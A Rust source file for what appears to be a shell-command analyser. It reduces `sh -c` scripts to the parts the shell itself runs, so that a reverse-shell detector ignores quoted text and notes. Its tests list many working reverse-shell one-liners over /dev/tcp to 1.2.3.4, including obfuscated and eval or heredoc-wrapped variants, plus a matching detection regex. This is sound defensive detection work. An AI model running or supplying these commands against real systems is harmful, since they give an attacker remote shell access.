// SPDX-License-Identifier: Apache-2.0
//! The `script` field: the part of a `sh -c` command line that the shell
//! runs itself.
//!
//! `git commit -m "... >& /dev/tcp/..."`, `cat > notes.md <<EOF` and
//! `grep '/dev/tcp/' src` carry an attack as text without running it. The
//! shell hands quoted words and here-documents to other programs as data,
//! so they are left out here, unless the pipeline they belong to runs text
//! (`echo "..." | sh`, `bash <<EOF`, `eval "..."`). A program started with
//! such an argument is judged at its own exec.
//!
//! Quotes inside words are resolved (`/dev/t''cp/` becomes `/dev/tcp/`).
//! The input is untrusted and may be cut in the middle: every construct may
//! end early.

/// Commands that run the text they are given.
const RUNS_TEXT: &[&str] = &["sh", "bash", "dash", "zsh", "ash", "ksh", "mksh", "fish", "busybox", "eval", "source"];
/// Nested command substitutions followed.
const MAX_DEPTH: usize = 8;

/// The script of a shell's argument vector: the argument after `-c` (also
/// `-lc`, `-ec`), reduced to what the shell runs, followed by its
/// positional parameters as `0=... 1=...`. Empty without `-c`.
pub fn script_of(argv: &[String]) -> String {
    let argv = super::eval::from_applet(argv);
    let mut i = 1;
    let mut has_c = false;
    while let Some(a) = argv.get(i) {
        let opt = a.strip_prefix('-').or_else(|| a.strip_prefix('+')).filter(|o| !o.is_empty());
        match opt {
            Some("-") => {
                i += 1;
                break;
            }
            Some(o) if o.starts_with('-') => {}
            Some(o) => {
                has_c |= a.starts_with('-') && o.contains('c');
                // `-o pipefail`, `-O extglob`: the option takes a value.
                if o.ends_with(['o', 'O']) {
                    i += 1;
                }
            }
            None => break,
        }
        i += 1;
    }
    if !has_c {
        return String::new();
    }
    let mut out = argv.get(i).map(|s| code_of(s)).unwrap_or_default();
    for (n, a) in argv.iter().skip(i + 1).enumerate() {
        out.push_str(&format!(" {n}={a}"));
    }
    out
}

/// Whether a shell was started to run a script (`-c` or a file) and ends with
/// it, not for someone to type into: terminals start `bash --init-file x`.
pub fn runs_script(argv: &[String]) -> bool {
    let mut args = super::eval::from_applet(argv).iter().skip(1);
    while let Some(a) = args.next() {
        let Some(o) = a.strip_prefix('-').or_else(|| a.strip_prefix('+')).filter(|o| !o.is_empty()) else { return a != "-" };
        match o {
            "-" => return args.next().is_some(),
            "-command" => return true,
            "-init-file" | "-rcfile" | "-interactive" | "-init-command" => return false,
            _ if o.starts_with('-') => {}
            _ if a.starts_with('-') && o.contains('c') => return true,
            _ if a.starts_with('-') && o.contains(['i', 's', 'C']) => return false,
            _ if o.ends_with(['o', 'O']) => {
                args.next();
            }
            _ => {}
        }
    }
    false
}

/// What the shell itself runs of `script`.
pub fn code_of(script: &str) -> String {
    let mut p = Parser { c: script.chars().collect(), i: 0, out: Vec::new() };
    p.commands(0);
    let runs_any = p.out.iter().any(Pipeline::runs_text);
    p.out.iter().map(|l| l.render(runs_any)).collect()
}

#[derive(Default)]
struct Word {
    text: String,
    quoted: bool,
    redirect: bool,
    command: bool,
}

impl Word {
    fn is_assignment(&self) -> bool {
        self.text.split_once('=').is_some_and(|(n, _)| !n.is_empty() && n.chars().all(|c| c.is_ascii_alphanumeric() || c == '_'))
    }
}

enum Token {
    Word(Word),
    /// Written as it stands: `|`, `>&`, `2>`.
    Op(String),
    /// A here-document's body.
    Body(String),
}

/// Commands joined by `|`, and the separator that ended them.
#[derive(Default)]
struct Pipeline {
    tokens: Vec<Token>,
    end: String,
}

impl Pipeline {
    fn runs_text(&self) -> bool {
        self.tokens.iter().any(|t| match t {
            Token::Word(w) if !w.redirect && (w.command || !w.quoted) => {
                let base = w.text.rsplit('/').next().unwrap_or("");
                RUNS_TEXT.contains(&base) || (w.command && w.text == ".")
            }
            _ => false,
        })
    }

    fn render(&self, runs_any: bool) -> String {
        let keep = self.runs_text();
        let mut s = String::new();
        for t in &self.tokens {
            match t {
                Token::Op(o) => s.push_str(o),
                Token::Body(b) if keep => s.push_str(b),
                Token::Body(_) => {}
                Token::Word(w) => {
                    let data = w.quoted && !w.redirect && !w.command && !keep;
                    let shown = if data && w.is_assignment() {
                        runs_any || w.text.contains("=/dev/")
                    } else {
                        !data
                    };
                    s.push_str(if shown { &w.text } else { "''" });
                    s.push(' ');
                }
            }
        }
        s.push_str(&self.end);
        s
    }
}

struct Parser {
    c: Vec<char>,
    i: usize,
    out: Vec<Pipeline>,
}

impl Parser {
    fn peek(&self, ahead: usize) -> Option<char> {
        self.c.get(self.i + ahead).copied()
    }

    fn at(&self, s: &str) -> bool {
        s.chars().enumerate().all(|(n, c)| self.peek(n) == Some(c))
    }

    /// Parses commands up to the end or an unmatched `)`.
    fn commands(&mut self, depth: usize) {
        let mut line = Pipeline::default();
        let mut command_next = true;
        let mut redirect_next = false;
        // (delimiter, strips tabs, expands substitutions)
        let mut heredocs: Vec<(String, bool, bool)> = Vec::new();
        let mut parens = 0usize;
        while let Some(c) = self.peek(0) {
            let rest_is_and = c == '&' && self.peek(1) != Some('>');
            match c {
                ' ' | '\t' | '\r' => self.i += 1,
                '\\' if self.peek(1) == Some('\n') => self.i += 2,
                '#' => {
                    while self.peek(0).is_some_and(|c| c != '\n') {
                        self.i += 1;
                    }
                }
                '\n' => {
                    self.i += 1;
                    for (delim, tabs, expands) in std::mem::take(&mut heredocs) {
                        let body = self.heredoc(&delim, tabs);
                        if expands {
                            self.substitutions(&body, depth);
                        }
                        line.tokens.push(Token::Body(body));
                    }
                    self.end(&mut line, "\n");
                    (command_next, redirect_next) = (true, false);
                }
                ')' if parens == 0 && depth > 0 => {
                    self.i += 1;
                    break;
                }
                ';' | '(' | ')' => {
                    self.i += 1;
                    match c {
                        '(' => parens += 1,
                        ')' => parens = parens.saturating_sub(1),
                        _ => {}
                    }
                    self.end_keeping(&mut line, &c.to_string(), &heredocs);
                    (command_next, redirect_next) = (true, false);
                }
                '|' | '&' if self.at("||") || self.at("&&") || rest_is_and => {
                    let n = if self.at("||") || self.at("&&") { 2 } else { 1 };
                    let sep: String = self.c[self.i..self.i + n].iter().collect();
                    self.i += n;
                    self.end_keeping(&mut line, &sep, &heredocs);
                    (command_next, redirect_next) = (true, false);
                }
                '|' => {
                    self.i += if self.peek(1) == Some('&') { 2 } else { 1 };
                    line.tokens.push(Token::Op("| ".into()));
                    (command_next, redirect_next) = (true, false);
                }
                '<' if self.at("<<<") => {
                    self.i += 3;
                    line.tokens.push(Token::Op("<<< ".into()));
                }
                '<' if self.at("<<") => {
                    self.i += 2;
                    let tabs = self.peek(0) == Some('-');
                    if tabs {
                        self.i += 1;
                    }
                    while matches!(self.peek(0), Some(' ' | '\t')) {
                        self.i += 1;
                    }
                    let w = self.word(depth);
                    line.tokens.push(Token::Op("<< ".into()));
                    if !w.text.is_empty() {
                        heredocs.push((w.text, tabs, !w.quoted));
                    }
                }
                '<' | '>' if self.peek(1) == Some('(') => {
                    // Process substitution: commands of its own.
                    self.i += 2;
                    self.nested(depth);
                }
                '<' | '>' | '&' => {
                    let start = self.i;
                    while matches!(self.peek(0), Some('<' | '>' | '&' | '|')) && self.i - start < 3 {
                        self.i += 1;
                    }
                    line.tokens.push(Token::Op(self.c[start..self.i].iter().collect()));
                    redirect_next = true;
                }
                _ => {
                    let before = self.i;
                    let mut w = self.word(depth);
                    if self.i == before {
                        self.i += 1; // never stand still
                        continue;
                    }
                    w.redirect = std::mem::take(&mut redirect_next);
                    if command_next && !w.redirect && !w.is_assignment() {
                        w.command = true;
                        // `if`, `do`, `sudo`...: the command follows.
                        command_next = !w.quoted
                            && matches!(
                                w.text.as_str(),
                                "if" | "then" | "else" | "elif" | "do" | "while" | "until" | "!" | "{" | "time" | "sudo" | "env" | "exec" | "nohup" | "setsid" | "command" | "builtin"
                            );
                    }
                    line.tokens.push(Token::Word(w));
                }
            }
        }
        for (delim, tabs, _) in heredocs {
            let body = self.heredoc(&delim, tabs);
            line.tokens.push(Token::Body(body));
        }
        self.end(&mut line, " ");
    }

    fn end(&mut self, line: &mut Pipeline, sep: &str) {
        let mut l = std::mem::take(line);
        l.end = format!("{sep} ");
        self.out.push(l);
    }

    /// Ends a pipeline in the middle of a line. A here-document announced
    /// on it is read at the line's end; until then its pipeline stays open,
    /// so the text is kept when any command of the line runs text.
    fn end_keeping(&mut self, line: &mut Pipeline, sep: &str, heredocs: &[(String, bool, bool)]) {
        if heredocs.is_empty() {
            self.end(line, sep);
        } else {
            line.tokens.push(Token::Op(format!("{sep} ")));
        }
    }

    fn nested(&mut self, depth: usize) {
        if depth < MAX_DEPTH {
            self.commands(depth + 1);
        }
    }

    /// The lines up to `delim`; the text may be cut before it.
    fn heredoc(&mut self, delim: &str, tabs: bool) -> String {
        let mut body = String::new();
        while self.i < self.c.len() {
            let end = self.c[self.i..].iter().position(|c| *c == '\n').map_or(self.c.len(), |n| self.i + n);
            let line: String = self.c[self.i..end].iter().collect();
            self.i = (end + 1).min(self.c.len());
            if (if tabs { line.trim_start_matches('\t') } else { &line }) == delim {
                break;
            }
            body.push_str(&line);
            body.push('\n');
        }
        body
    }

    /// Runs the parser over `$(...)` and backticks inside expanded text.
    fn substitutions(&mut self, text: &str, depth: usize) {
        if depth >= MAX_DEPTH {
            return;
        }
        let mut p = Parser { c: text.chars().collect(), i: 0, out: Vec::new() };
        while let Some(c) = p.peek(0) {
            match c {
                '\\' => p.i += 2,
                '$' if p.peek(1) == Some('(') => {
                    p.i += 2;
                    p.nested(depth);
                }
                '`' => p.backtick(depth),
                _ => p.i += 1,
            }
        }
        self.out.append(&mut p.out);
    }

    fn backtick(&mut self, depth: usize) {
        self.i += 1;
        let start = self.i;
        while self.peek(0).is_some_and(|c| c != '`') {
            self.i += 1;
        }
        let end = self.i.min(self.c.len());
        self.i += 1;
        if depth < MAX_DEPTH {
            let mut p = Parser { c: self.c[start..end].to_vec(), i: 0, out: Vec::new() };
            p.commands(depth + 1);
            self.out.append(&mut p.out);
        }
    }

    /// The rest of a `$'...'` string; `\x2f` and `\057` hide a slash.
    fn ansi_quoted(&mut self, w: &mut Word) {
        while let Some(c) = self.peek(0) {
            self.i += 1;
            match c {
                '\'' => return,
                '\\' => {
                    let Some(n) = self.peek(0) else { return };
                    let (radix, max, skip) = match n {
                        'x' => (16, 2, 1),
                        'u' => (16, 4, 1),
                        'U' => (16, 8, 1),
                        '0'..='7' => (8, 3, 0),
                        _ => {
                            self.i += 1;
                            w.text.push(n);
                            continue;
                        }
                    };
                    self.i += skip;
                    let digits: String = self.c[self.i.min(self.c.len())..].iter().take(max).take_while(|d| d.is_digit(radix)).collect();
                    self.i += digits.len();
                    w.text.extend(u32::from_str_radix(&digits, radix).ok().and_then(char::from_u32));
                }
                _ => w.text.push(c),
            }
        }
    }

    /// One word with its quotes resolved. Command substitutions inside it
    /// become pipelines of their own.
    fn word(&mut self, depth: usize) -> Word {
        let mut w = Word::default();
        while let Some(c) = self.peek(0) {
            match c {
                ' ' | '\t' | '\r' | '\n' | ';' | '|' | '&' | '<' | '>' | '(' | ')' => break,
                '\\' => {
                    if let Some(n) = self.peek(1).filter(|n| *n != '\n') {
                        w.text.push(n);
                    }
                    self.i += 2;
                }
                // $'...' reads escapes; $"..." is a plain quoted string.
                '$' if self.peek(1) == Some('"') => self.i += 1,
                '$' if self.peek(1) == Some('\'') => {
                    w.quoted = true;
                    self.i += 2;
                    self.ansi_quoted(&mut w);
                }
                '\'' => {
                    w.quoted = true;
                    self.i += 1;
                    while let Some(c) = self.peek(0) {
                        self.i += 1;
                        if c == '\'' {
                            break;
                        }
                        w.text.push(c);
                    }
                }
                '"' => {
                    w.quoted = true;
                    self.i += 1;
                    self.double_quoted(&mut w, depth);
                }
                '$' if self.peek(1) == Some('(') => {
                    self.i += 2;
                    self.nested(depth);
                    w.text.push_str("$()");
                }
                '`' => {
                    self.backtick(depth);
                    w.text.push_str("$()");
                }
                _ => {
                    w.text.push(c);
                    self.i += 1;
                }
            }
        }
        self.i = self.i.min(self.c.len());
        w
    }

    fn double_quoted(&mut self, w: &mut Word, depth: usize) {
        while let Some(c) = self.peek(0) {
            match c {
                '"' => {
                    self.i += 1;
                    return;
                }
                '\\' if matches!(self.peek(1), Some('$' | '`' | '"' | '\\')) => {
                    w.text.extend(self.peek(1));
                    self.i += 2;
                }
                '$' if self.peek(1) == Some('(') => {
                    self.i += 2;
                    self.nested(depth);
                    w.text.push_str("$()");
                }
                '`' => {
                    self.backtick(depth);
                    w.text.push_str("$()");
                }
                _ => {
                    w.text.push(c);
                    self.i += 1;
                }
            }
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn hit(s: &str) -> bool {
        let code = code_of(s);
        regex_lite::Regex::new(r"([<>]&?\s*|\b\w+=)/dev/(tcp|udp)/").unwrap().is_match(&code)
    }

    #[test]
    fn a_shell_that_opens_the_connection_itself_is_seen() {
        for s in [
            "bash -i >& /dev/tcp/1.2.3.4/4444 0>&1",
            "exec 5<>/dev/tcp/1.2.3.4/4444; cat <&5 | while read l; do $l 2>&5 >&5; done",
            "0<&196;exec 196<>/dev/tcp/1.2.3.4/44; sh <&196 >&196 2>&196",
            "sh -i >& \"/dev/tcp/1.2.3.4/4444\" 0>&1",
            "sh -i >& $'/dev/tcp/1.2.3.4/44'",
            "sh -i >& $\"/dev/tcp/1.2.3.4/44\"",
            "sh -i >& $'\\x2fdev\\057tcp/1.2.3.4/44'",
            "bash -i >& /dev/t''cp/1.2.3.4/4444",
            "bash -i >& /dev/t\\cp/1.2.3.4/4444",
            "D=/dev/tcp/1.2.3.4/4444; bash -i >& $D",
            "D=\"/dev/tcp/1.2.3.4/4444\"; bash -i >& $D",
            "echo \"$(bash -i >& /dev/tcp/1.2.3.4/4444)\"",
            "echo `cat < /dev/tcp/1.2.3.4/4444`",
            "(cd /; sh -i > /dev/udp/1.2.3.4/53)",
            "true &&\\\n sh -i >& /dev/tcp/1.2.3.4/44",
        ] {
            assert!(hit(s), "{s:?} -> {:?}", code_of(s));
        }
    }

    #[test]
    fn text_handed_to_a_shell_counts() {
        for s in [
            "echo 'bash -i >& /dev/tcp/1.2.3.4/4444 0>&1' | bash",
            "bash -c 'bash -i >& /dev/tcp/1.2.3.4/4444'",
            "nohup setsid /bin/bash -c \"sh -i >& /dev/tcp/1.2.3.4/4444\" &",
            "eval \"exec 3<>/dev/tcp/1.2.3.4/44\"",
            "bash <<EOF\nsh -i >& /dev/tcp/1.2.3.4/4444\nEOF",
            "cat <<'E' | sh\nsh -i >& /dev/tcp/1.2.3.4/4444\nE\n",
            "cat <<E\n$(sh -i >& /dev/tcp/1.2.3.4/4444)\nE\n",
            "p='sh -i >& /dev/tcp/1.2.3.4/4444'; eval $p",
            "bash <<< 'sh -i >& /dev/tcp/1.2.3.4/4444'",
        ] {
            assert!(hit(s), "{s:?} -> {:?}", code_of(s));
        }
    }

    #[test]
    fn text_handed_to_other_programs_does_not() {
        // Host, 2026-12-18: a coding assistant's command with a here-document
        // about reverse shells was reported as critical.
        for s in [
            "cat > notes.md <<'EOF'\nbash -i >& /dev/tcp/1.2.3.4/4444 0>&1\nEOF\ngit add notes.md",
            "python3 - <<'PY'\nx = 'bash -i >& /dev/tcp/1.2.3.4/4444'\nPY",
            "git commit -m \"$(cat <<'EOF'\nfix: sh -i >& /dev/tcp/1.2.3.4/44 is seen\nEOF\n)\"",
            "git commit -m 'detect bash -i >& /dev/tcp/1.2.3.4/4444'",
            "grep -rn '>& /dev/tcp/' src && cargo test",
            "grep -rn /dev/tcp/ src",
            "echo \"exec 3<>/dev/tcp/1.2.3.4/44\" >> notes.txt",
            "cat > x <<'EOF'\n>& /dev/tcp/1.2.3.4/4444 cut before the end",
            "ls # bash -i >& /dev/tcp/1.2.3.4/4444",
        ] {
            assert!(!hit(s), "{s:?} -> {:?}", code_of(s));
        }
    }

    #[test]
    fn the_script_is_the_argument_after_c() {
        let v = |a: &[&str]| a.iter().map(|s| s.to_string()).collect::<Vec<_>>();
        assert_eq!(script_of(&v(&["bash", "-c", "id"])).trim(), "id");
        assert_eq!(script_of(&v(&["bash", "-o", "pipefail", "-lc", "id"])).trim(), "id");
        assert_eq!(script_of(&v(&["bash", "--norc", "-ec", "id"])).trim(), "id");
        assert_eq!(script_of(&v(&["bash", "x.sh", "-c", "id"])), "", "arguments of a script file");
        assert_eq!(script_of(&v(&["bash"])), "");
        assert!(script_of(&v(&["bash", "-c", "exec 3<>$0", "/dev/tcp/1.2.3.4/44"])).contains("0=/dev/tcp/"));
    }

    #[test]
    fn broken_input_ends() {
        for s in ["$(", "\"$(", "`", "'", "\"", "\\", "<<", "<<<", "a <<'", "((((", "))))", ">&", "&>", "|&", "<(", "$(`\"$("] {
            code_of(s);
        }
        code_of(&"$(".repeat(5000));
        code_of(&"\"$(".repeat(5000));
        code_of(&"<<a ".repeat(5000));
    }
}
